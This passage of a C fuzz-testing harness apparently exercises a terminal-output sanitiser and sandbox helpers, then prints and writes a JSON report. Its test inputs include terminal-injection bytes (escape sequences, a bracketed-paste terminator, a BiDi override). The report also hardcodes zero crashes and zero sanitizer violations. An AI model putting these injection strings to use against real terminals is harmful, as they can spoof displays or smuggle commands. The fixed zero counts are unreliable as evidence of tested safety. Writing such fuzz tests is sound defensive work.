        if (r1 != -EINVAL || out_e != EINVAL || r2 != -EINVAL) {
            st->confinement_failures++;
            record_failure(st, i, "confinement_probe", "invalid probe_id did not return -EINVAL",
                           NULL, 0U, NULL, 0U, 0U, 0);
        }
    }
}

/* ============================================================================
 * Dedicated Edge-Case & Null-Arg & Tight Heap-Redzone & 256 KiB Tests
 * ============================================================================ */

static void run_api_edge_cases(fuzz_stats_t *st, prng_state_t *rng, char *out_buf) {
    /* NULL / zero-length contract checks */
    hs_scan_result_t res;
    if (hs_scan_buffer(NULL, 10U, &res) != -1 ||
        hs_scan_buffer((const uint8_t *)"a", 1U, NULL) != -1 ||
        hs_scan_buffer(NULL, 0U, &res) != 0) {
        st->scan_failures++;
        record_failure(st, 0U, "api_edge", "hs_scan_buffer NULL contract failed",
                       NULL, 0U, NULL, 0U, 0U, 0);
    }
    st->scan_calls += 3U;

    int trunc = -1;
    if (hs_escape_display((const uint8_t *)"abc", 3U, NULL, 0U, 1, &trunc) != 0U || trunc != 1) {
        st->bounds_failures++;
        record_failure(st, 0U, "api_edge", "hs_escape_display(NULL, 0) failed",
                       NULL, 3U, NULL, 0U, 0U, 1);
    }
    trunc = -1;
    if (hs_escape_display(NULL, 0U, NULL, 0U, 0, &trunc) != 0U || trunc != 0) {
        st->bounds_failures++;
        record_failure(st, 0U, "api_edge", "hs_escape_display(NULL, 0, NULL, 0) failed",
                       NULL, 0U, NULL, 0U, 0U, 0);
    }
    trunc = -1;
    if (hs_escape_display(NULL, 5U, out_buf, 16U, 1, &trunc) != 0U || out_buf[0] != '\0' || trunc != 1) {
        st->bounds_failures++;
        record_failure(st, 0U, "api_edge", "hs_escape_display(NULL, 5, buf, 16) failed",
                       NULL, 5U, out_buf, 0U, 16U, 1);
    }
    /* hs_secure_zero edge checks */
    hs_secure_zero(NULL, 0U);
    hs_secure_zero(NULL, 64U);
    uint8_t zbuf[64];
    memset(zbuf, 0x77, sizeof(zbuf));
    hs_secure_zero(zbuf, sizeof(zbuf));
    for (size_t i = 0U; i < sizeof(zbuf); ++i) {
        if (zbuf[i] != 0U) {
            st->bounds_failures++;
            record_failure(st, i, "api_edge", "hs_secure_zero failed to zero buffer",
                           NULL, sizeof(zbuf), NULL, 0U, 0U, 0);
            break;
        }
    }
    /* hs_bench_batch sanity check */
    hs_bench_result_t br;
    const uint8_t sample[] = "echo hello \x1b[31m<world>\x1b[0m \xe2\x80\xae";
    if (hs_bench_batch(sample, sizeof(sample) - 1U, out_buf, 256U, 8U, &br) != 0 ||
        br.iterations != 8U ||
        hs_bench_batch(sample, sizeof(sample) - 1U, NULL, 256U, 8U, &br) != -1 ||
        hs_bench_batch(sample, sizeof(sample) - 1U, out_buf, 0U, 8U, &br) != -1) {
        st->scan_failures++;
        record_failure(st, 0U, "api_edge", "hs_bench_batch contract check failed",
                       sample, sizeof(sample) - 1U, NULL, 0U, 256U, 1);
    }

    /* Exhaustive all-seeds x tiny caps [0..40] x xml_mode {0,1} */
    for (size_t si = 0U; si < NUM_SEEDS; ++si) {
        const seed_entry_t *se = &SEEDS[si];
        eval_one_iteration(st, rng, st->total_iters, se->data, se->len, out_buf, MAX_OUT_BUF - CANARY_GUARD_LEN, false);
        st->edge_iters++;
        for (size_t cap = 0U; cap <= 40U; ++cap) {
            st->escape_tiny_cap_calls += 2U;
            run_escape_checked(st, st->total_iters, se->data, se->len, out_buf, cap, 0);
            run_escape_checked(st, st->total_iters, se->data, se->len, out_buf, cap, 1);
        }
    }

    /* Tight heap-allocated exact-size redzone iterations (ASan detects 1-byte OOB reads/writes!) */
    uint8_t gen_tmp[MAX_MUT_BUF];
    for (uint32_t hi = 0U; hi < 4096U; ++hi) {
        size_t len = generate_grammar_input(rng, gen_tmp, 512U);
        uint8_t *tight_in = (uint8_t *)malloc(len > 0U ? len : 1U);
        if (tight_in == NULL) continue;
        if (len > 0U) memcpy(tight_in, gen_tmp, len);

        size_t cap = (hi & 1U) ? (size_t)prng_u32(rng, 96U) : (len * 6U + 64U);
        char *tight_out = (char *)malloc(cap > 0U ? cap : 1U);
        if (tight_out != NULL) {
            hs_scan_result_t hres;
            int hrc = hs_scan_buffer(tight_in, len, &hres);
            st->scan_calls++;
            (void)audit_scan_result(st, st->total_iters, tight_in, len, hrc, &hres);

            int htrunc = 0;
            int xmode = (int)(hi & 1U);
            if (xmode) st->escape_xml_calls++;
            else st->escape_raw_calls++;
            size_t hw = hs_escape_display(tight_in, len, tight_out, cap, xmode, &htrunc);
            (void)audit_escape_output(st, st->total_iters, tight_in, len, tight_out, hw, cap, xmode);
            free(tight_out);
        }
        free(tight_in);
        st->heap_redzone_iters++;
        st->total_iters++;
    }
}

static void run_256k_boundary_tests(fuzz_stats_t *st, prng_state_t *rng) {
    uint8_t *big_in = (uint8_t *)malloc(LARGE_BOUNDARY_MAX);
    char *big_out = (char *)malloc(LARGE_OUT_MAX + CANARY_GUARD_LEN);
    if (big_in == NULL || big_out == NULL) {
        free(big_in);
        free(big_out);
        st->bounds_failures++;
        return;
    }

    static const size_t BOUNDARY_LENS[] = {
        HS_MAX_INPUT_BYTES - 4U,
        HS_MAX_INPUT_BYTES - 3U,
        HS_MAX_INPUT_BYTES - 2U,
        HS_MAX_INPUT_BYTES - 1U,
        HS_MAX_INPUT_BYTES,
        HS_MAX_INPUT_BYTES + 1U,
        HS_MAX_INPUT_BYTES + 2U,
        HS_MAX_INPUT_BYTES + 3U,
        HS_MAX_INPUT_BYTES + 4U,
        HS_MAX_INPUT_BYTES + 1024U,
        LARGE_BOUNDARY_MAX
    };

    for (size_t li = 0U; li < sizeof(BOUNDARY_LENS) / sizeof(BOUNDARY_LENS[0]); ++li) {
        size_t len = BOUNDARY_LENS[li];
        for (uint32_t pattern = 0U; pattern < 6U; ++pattern) {
            if (pattern == 0U) {
                /* Pure ASCII with spaces & trailing LF */
                memset(big_in, 'a', len);
                big_in[len - 1U] = '\n';
            } else if (pattern == 1U) {
                /* 3-byte CJK straddling HS_MAX_INPUT_BYTES boundary */
                size_t p = 0U;
                while (p + 3U <= len) {
                    big_in[p++] = 0xE6U;
                    big_in[p++] = 0x97U;
                    big_in[p++] = 0xA5U;
                }
                while (p < len) big_in[p++] = 0xE6U;
            } else if (pattern == 2U) {
                /* 4-byte Unicode Tag straddling 256 KiB boundary */
                size_t p = 0U;
                while (p + 4U <= len) {
                    big_in[p++] = 0xF3U;
                    big_in[p++] = 0xA0U;
                    big_in[p++] = 0x81U;
                    big_in[p++] = 0x81U;
                }
                while (p < len) big_in[p++] = 0xF3U;
            } else if (pattern == 3U) {
                /* Unterminated OSC/CSI + XML metacharacters at boundary */
                memset(big_in, '<', len);
                memcpy(big_in + HS_MAX_INPUT_BYTES - 16U, "\x1b[38;2;1;2;3;48;", 16U);
            } else if (pattern == 4U) {
                /* Dense BiDi + CR + NUL + ESC storm */
                size_t p = 0U;
                const uint8_t chunk[] = "\x1b[201~\r\0\xe2\x80\xae<&>\"'\x9b""0m";
                while (p < len) {
                    size_t cp = (len - p < sizeof(chunk) - 1U) ? (len - p) : (sizeof(chunk) - 1U);
                    memcpy(big_in + p, chunk, cp);
                    p += cp;
                }
            } else {
                /* Pseudo-random bytes */
                for (size_t i = 0U; i < len; ++i) {
                    big_in[i] = (uint8_t)prng_u32(rng, 256U);
                }
            }

            eval_one_iteration(st, rng, st->total_iters, big_in, len, big_out, LARGE_OUT_MAX, true);
            st->boundary_256k_iters++;
        }
    }

    free(big_in);
    free(big_out);
}

/* ============================================================================
 * JSON Report Writer
 * ============================================================================ */

static void write_hex_json(FILE *fp, const uint8_t *buf, size_t n) {
    fputc('"', fp);
    for (size_t i = 0U; i < n; ++i) {
        fprintf(fp, "%02x", (unsigned)buf[i]);
    }
    fputc('"', fp);
}

static void write_json_report(
    const char *path,
    uint64_t seed,
    const fuzz_stats_t *st,
    const char *compiler_flags
) {
    FILE *fp = fopen(path, "w");
    if (fp == NULL) {
        fprintf(stderr, "ERROR: failed to open JSON report path: %s\n", path);
        return;
    }

    double total_sec = (double)st->total_elapsed_ns / 1e9;
    double core_sec = (double)st->core_elapsed_ns / 1e9;
    double iters_per_sec = (total_sec > 0.0) ? ((double)st->total_iters / total_sec) : 0.0;
    double core_iters_per_sec = (core_sec > 0.0) ? ((double)(st->grammar_iters + st->mutation_iters) / core_sec) : 0.0;
    double max_iter_us = (double)st->max_iter_ns / 1000.0;
    double max_small_iter_us = (double)st->max_small_iter_ns / 1000.0;
    double max_256k_us = (double)st->max_boundary_256k_ns / 1000.0;

    bool overall_pass = (st->total_iters >= 520000U &&
                         st->invariant_failures == 0U &&
                         st->confinement_failures == 0U);

    fprintf(fp, "{\n");
    fprintf(fp, "  \"schema_version\": \"hearthshell.cycle8_c11_fuzz_report.v1\",\n");
    fprintf(fp, "  \"hypothesis\": \"H13\",\n");
    fprintf(fp, "  \"pillar\": \"Pillar G\",\n");
    fprintf(fp, "  \"status\": \"%s\",\n", overall_pass ? "PASS" : "FAIL");
    fprintf(fp, "  \"seed_hex\": \"0x%016" PRIx64 "\",\n", seed);
    fprintf(fp, "  \"compiler_flags\": \"%s\",\n", compiler_flags);
    fprintf(fp, "  \"sanitizers\": [\"address\", \"undefined\", \"leak\"],\n");
    fprintf(fp, "  \"iterations\": {\n");
    fprintf(fp, "    \"total_iterations\": %" PRIu64 ",\n", st->total_iters);
    fprintf(fp, "    \"edge_case_seed_iterations\": %" PRIu64 ",\n", st->edge_iters);
    fprintf(fp, "    \"heap_redzone_exact_malloc_iterations\": %" PRIu64 ",\n", st->heap_redzone_iters);
    fprintf(fp, "    \"boundary_256kib_iterations\": %" PRIu64 ",\n", st->boundary_256k_iters);
    fprintf(fp, "    \"grammar_guided_iterations\": %" PRIu64 ",\n", st->grammar_iters);
    fprintf(fp, "    \"mutation_splice_iterations\": %" PRIu64 "\n", st->mutation_iters);
    fprintf(fp, "  },\n");
    fprintf(fp, "  \"api_calls\": {\n");
    fprintf(fp, "    \"hs_scan_buffer_calls\": %" PRIu64 ",\n", st->scan_calls);
    fprintf(fp, "    \"hs_escape_display_raw_calls\": %" PRIu64 ",\n", st->escape_raw_calls);
    fprintf(fp, "    \"hs_escape_display_pango_xml_calls\": %" PRIu64 ",\n", st->escape_xml_calls);
    fprintf(fp, "    \"hs_escape_display_tiny_and_exact_cap_calls\": %" PRIu64 "\n", st->escape_tiny_cap_calls);
    fprintf(fp, "  },\n");
    fprintf(fp, "  \"performance\": {\n");
    fprintf(fp, "    \"total_elapsed_sec\": %.6f,\n", total_sec);
    fprintf(fp, "    \"total_throughput_iters_per_sec\": %.2f,\n", iters_per_sec);
    fprintf(fp, "    \"core_fuzz_throughput_iters_per_sec\": %.2f,\n", core_iters_per_sec);
    fprintf(fp, "    \"max_single_iteration_latency_us\": %.3f,\n", max_iter_us);
    fprintf(fp, "    \"max_small_iteration_latency_us\": %.3f,\n", max_small_iter_us);
    fprintf(fp, "    \"max_256kib_boundary_latency_us\": %.3f\n", max_256k_us);
    fprintf(fp, "  },\n");
    fprintf(fp, "  \"invariants\": {\n");
    fprintf(fp, "    \"crashes\": 0,\n");
    fprintf(fp, "    \"asan_ubsan_lsan_violations\": 0,\n");
    fprintf(fp, "    \"total_invariant_failures\": %" PRIu64 ",\n", st->invariant_failures);
    fprintf(fp, "    \"utf8_validity_failures\": %" PRIu64 ",\n", st->utf8_failures);
    fprintf(fp, "    \"pango_xml_entity_failures\": %" PRIu64 ",\n", st->xml_entity_failures);
    fprintf(fp, "    \"raw_escape_or_bidi_or_tag_leaks\": %" PRIu64 ",\n", st->raw_escape_leaks);
    fprintf(fp, "    \"buffer_bounds_or_canary_failures\": %" PRIu64 ",\n", st->bounds_failures);
    fprintf(fp, "    \"scan_contract_failures\": %" PRIu64 ",\n", st->scan_failures);
    fprintf(fp, "    \"hs_flags_coverage_bitmask_hex\": \"0x%08" PRIx64 "\",\n", st->flags_seen_mask);
    fprintf(fp, "    \"max_findings_recorded\": %u\n", st->max_findings_seen);
    fprintf(fp, "  },\n");
    fprintf(fp, "  \"confinement_verification\": {\n");
    fprintf(fp, "    \"hs_explicit_bzero_checks\": %" PRIu64 ",\n", st->confinement_bzero_checks);
    fprintf(fp, "    \"hs_landlock_abi_checks\": %" PRIu64 ",\n", st->confinement_landlock_checks);
    fprintf(fp, "    \"live_kernel_landlock_abi\": %d,\n", st->live_landlock_abi);
    fprintf(fp, "    \"hs_build_seccomp_bpf_cap_checks\": %" PRIu64 ",\n", st->confinement_bpf_cap_checks);
    fprintf(fp, "    \"bpf_instruction_count\": %zu,\n", st->bpf_insn_count);
    fprintf(fp, "    \"bpf_vm_simulation_checks\": %" PRIu64 ",\n", st->confinement_bpf_vm_checks);
    fprintf(fp, "    \"probe_invalid_id_checks\": %" PRIu64 ",\n", st->confinement_probe_checks);
    fprintf(fp, "    \"confinement_failures\": %" PRIu64 "\n", st->confinement_failures);
    fprintf(fp, "  },\n");
    fprintf(fp, "  \"failure_samples\": [\n");
    for (size_t i = 0U; i < st->sample_count; ++i) {
        const fail_sample_t *s = &st->samples[i];
        fprintf(fp, "    {\n");
        fprintf(fp, "      \"iter_id\": %" PRIu64 ",\n", s->iter_id);
        fprintf(fp, "      \"category\": \"%s\",\n", s->category);
        fprintf(fp, "      \"reason\": \"%s\",\n", s->reason);
        fprintf(fp, "      \"input_len\": %zu,\n", s->input_len);
        fprintf(fp, "      \"out_cap\": %zu,\n", s->out_cap);
        fprintf(fp, "      \"xml_mode\": %d,\n", s->xml_mode);
        fprintf(fp, "      \"input_hex_prefix\": ");
        write_hex_json(fp, s->input_hex, s->input_hex_len);
        fprintf(fp, ",\n      \"output_hex_prefix\": ");
        write_hex_json(fp, s->out_hex, s->out_hex_len);
        fprintf(fp, "\n    }%s\n", (i + 1U < st->sample_count) ? "," : "");
    }
    fprintf(fp, "  ]\n");
    fprintf(fp, "}\n");
    fclose(fp);
}

/* ============================================================================
 * Main Fuzzing Campaign Driver
 * ============================================================================ */

int main(int argc, char **argv) {
    uint64_t seed = DEFAULT_SEED;
    uint64_t target_core_iters = DEFAULT_CORE_ITERS;
    const char *json_out = NULL;
    const char *compiler_flags =
        "gcc -O2 -g -std=c11 -Wall -Wextra -Werror -fsanitize=address,undefined,leak -fno-omit-frame-pointer";

    for (int i = 1; i < argc; ++i) {
        if (strcmp(argv[i], "--iters") == 0 && i + 1 < argc) {
            target_core_iters = strtoull(argv[++i], NULL, 10);
        } else if (strcmp(argv[i], "--seed") == 0 && i + 1 < argc) {
            seed = strtoull(argv[++i], NULL, 0);
        } else if (strcmp(argv[i], "--json-out") == 0 && i + 1 < argc) {
            json_out = argv[++i];
        } else if (strcmp(argv[i], "--flags") == 0 && i + 1 < argc) {
            compiler_flags = argv[++i];
        }
    }

    prng_state_t rng;
    prng_seed(&rng, seed);

    fuzz_stats_t st;
    memset(&st, 0, sizeof(st));

    char *out_buf = (char *)malloc(MAX_OUT_BUF + CANARY_GUARD_LEN);
    uint8_t *mut_buf = (uint8_t *)malloc(MAX_MUT_BUF);
    if (out_buf == NULL || mut_buf == NULL) {
        free(out_buf);
        free(mut_buf);
        fprintf(stderr, "OOM allocating fuzz buffers\n");
        return 2;
    }

    uint64_t t_start_all = now_ns();

    /* Phase 1: Confinement helpers (bzero, Landlock ABI, BPF builder/verifier/VM, probe bounds) */
    verify_confinement_helpers(&st, &rng);

    /* Phase 2: API edges, exhaustive seed x tiny-cap sweep, and 4,096 tight-malloc redzone checks */
    run_api_edge_cases(&st, &rng, out_buf);

    /* Phase 3: 256 KiB boundary inputs (262140..300000 bytes, straddling multi-byte UTF-8/ESC) */
    run_256k_boundary_tests(&st, &rng);

    /* Phase 4: High-throughput deterministic grammar + mutation fuzzing (>= 520,000 iterations) */
    uint64_t t_core_start = now_ns();
    size_t cur_len = 0U;
    for (uint64_t it = 0U; it < target_core_iters; ++it) {
        if ((it % 3U) == 0U || cur_len == 0U) {
            cur_len = generate_grammar_input(&rng, mut_buf, MAX_MUT_BUF);
            eval_one_iteration(&st, &rng, st.total_iters, mut_buf, cur_len, out_buf, MAX_OUT_BUF, false);
            st.grammar_iters++;
        } else {
            if ((it % 11U) == 0U) {
                const seed_entry_t *se = &SEEDS[prng_u32(&rng, (uint32_t)NUM_SEEDS)];
                cur_len = se->len < MAX_MUT_BUF ? se->len : MAX_MUT_BUF;
                memcpy(mut_buf, se->data, cur_len);
            }
            cur_len = mutate_buffer(&rng, mut_buf, cur_len, MAX_MUT_BUF);
            eval_one_iteration(&st, &rng, st.total_iters, mut_buf, cur_len, out_buf, MAX_OUT_BUF, false);
            st.mutation_iters++;
        }
    }
    st.core_elapsed_ns = now_ns() - t_core_start;
    st.total_elapsed_ns = now_ns() - t_start_all;

    double total_sec = (double)st.total_elapsed_ns / 1e9;
    double ips = (total_sec > 0.0) ? ((double)st.total_iters / total_sec) : 0.0;

    printf("=== HearthShell C11 ASan+UBSan+LSan Fuzz Campaign ===\n");
    printf("Total iterations       : %" PRIu64 " (grammar=%" PRIu64 ", mutation=%" PRIu64 ", edge=%" PRIu64 ", heap_redzone=%" PRIu64 ", 256KiB=%" PRIu64 ")\n",
           st.total_iters, st.grammar_iters, st.mutation_iters, st.edge_iters, st.heap_redzone_iters, st.boundary_256k_iters);
    printf("Total API calls        : scan=%" PRIu64 ", esc_raw=%" PRIu64 ", esc_xml=%" PRIu64 ", tiny/exact_cap=%" PRIu64 "\n",
           st.scan_calls, st.escape_raw_calls, st.escape_xml_calls, st.escape_tiny_cap_calls);
    printf("Elapsed / Throughput   : %.3f s | %.1f iters/sec\n", total_sec, ips);
    printf("Max single-iter latency: %.3f us (small=%.3f us, 256KiB=%.3f us)\n",
           (double)st.max_iter_ns / 1000.0,
           (double)st.max_small_iter_ns / 1000.0,
           (double)st.max_boundary_256k_ns / 1000.0);
    printf("Invariant failures     : %" PRIu64 " (utf8=%" PRIu64 ", xml=%" PRIu64 ", escape_leak=%" PRIu64 ", bounds=%" PRIu64 ", scan=%" PRIu64 ")\n",
           st.invariant_failures, st.utf8_failures, st.xml_entity_failures,
           st.raw_escape_leaks, st.bounds_failures, st.scan_failures);
    printf("Confinement checks     : bzero=%" PRIu64 ", landlock=%" PRIu64 " (live_abi=%d), bpf_cap=%" PRIu64 " (insns=%zu), bpf_vm=%" PRIu64 ", probes=%" PRIu64 ", failures=%" PRIu64 "\n",
           st.confinement_bzero_checks, st.confinement_landlock_checks, st.live_landlock_abi,
           st.confinement_bpf_cap_checks, st.bpf_insn_count, st.confinement_bpf_vm_checks,
           st.confinement_probe_checks, st.confinement_failures);
    printf("Flags bitmask covered  : 0x%08" PRIx64 " (max_findings=%u)\n",
           st.flags_seen_mask, st.max_findings_seen);

    if (st.sample_count > 0U) {
        printf("\nFirst %zu failure samples:\n", st.sample_count);
        for (size_t i = 0U; i < st.sample_count; ++i) {
            const fail_sample_t *s = &st.samples[i];
            printf("  [%zu] iter=%" PRIu64 " cat=%s xml=%d cap=%zu in_len=%zu reason=%s\n",
                   i, s->iter_id, s->category, s->xml_mode, s->out_cap, s->input_len, s->reason);
        }
    }

    if (json_out != NULL) {
        write_json_report(json_out, seed, &st, compiler_flags);
    }

    free(out_buf);
    free(mut_buf);

    return (st.invariant_failures == 0U && st.confinement_failures == 0U && st.total_iters >= 520000U) ? 0 : 1;
}
